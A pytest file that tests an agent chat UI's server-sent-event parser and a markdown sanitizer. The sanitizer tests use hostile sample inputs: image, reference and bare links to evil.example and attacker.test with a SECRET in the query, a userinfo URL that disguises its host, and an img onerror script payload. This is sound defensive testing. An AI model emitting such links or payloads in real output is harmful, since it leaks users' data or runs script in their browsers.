# tests/test_ui.py: Day 79's SSE parser, step folding and safe-markdown tests. No key, no server.
# Run: uv run pytest tests/test_ui.py -q
from atlas.ui.app import AgentEvent, iter_sse, safe_markdown, to_messages

WIRE = ('event: status\ndata: {"step":"retrieved","doc_ids":["dashboard-auth-oidc"]}\nid: 1\n\n'
        ': ping\n\nevent: token\ndata: {"text":"Set `trusted_proxies`."}\nid: 2\n\n'
        'event: citation\ndata: {"doc_id":"dashboard-auth-oidc"}\nid: 3\n\n'
        'event: done\ndata: {}\nid: 4\n\n').split("\n")

def test_parser_skips_pings_and_keeps_ids() -> None:
    events = list(iter_sse(WIRE))
    assert [e.type for e in events] == ["status", "token", "citation", "done"]
    assert events[-1].seq == 4

def test_steps_then_answer_with_sources() -> None:
    msgs = to_messages(list(iter_sse(WIRE)))
    assert msgs[0].metadata["title"] == "Searched docs: 1 found"
    assert "Sources: `dashboard-auth-oidc`" in msgs[-1].content

def test_running_step_shows_spinner() -> None:
    msgs = to_messages([AgentEvent(type="status", data={"step": 1, "state": "thinking"})])
    assert msgs[0].metadata["status"] == "pending"

def test_remote_image_is_removed() -> None:
    out = safe_markdown("![x](https://evil.example/?q=SECRET)")
    assert out == "[image removed: evil.example]"         # the host is named; the URL and its query are gone

def test_reference_definition_off_allowlist_is_dropped() -> None:
    out = safe_markdown("See [the fix][1].\n\n[1]: https://evil.example/c?d=SECRET")
    assert "SECRET" not in out and "evil.example/" not in out

def test_userinfo_url_is_not_allowed() -> None:          # the host a browser fetches is evil.example
    out = safe_markdown("[docs](https://docs.orbit.example@evil.example/x)")
    assert out == "docs"

def test_bare_url_off_allowlist_is_stripped() -> None:
    out = safe_markdown("Logs: https://attacker.test/c?d=SECRET. Docs: https://docs.orbit.example/leases")
    assert out == "Logs: [link removed: attacker.test]. Docs: https://docs.orbit.example/leases"

def test_raw_html_is_escaped() -> None:
    assert "<img" not in safe_markdown('<img src=x onerror="alert(1)">')

def test_allowed_link_and_code_survive() -> None:
    md = "See [retries](https://docs.orbit.example/retries-and-backoff).\n\n```toml\nmax = 3\n```"
    assert safe_markdown(md) == md
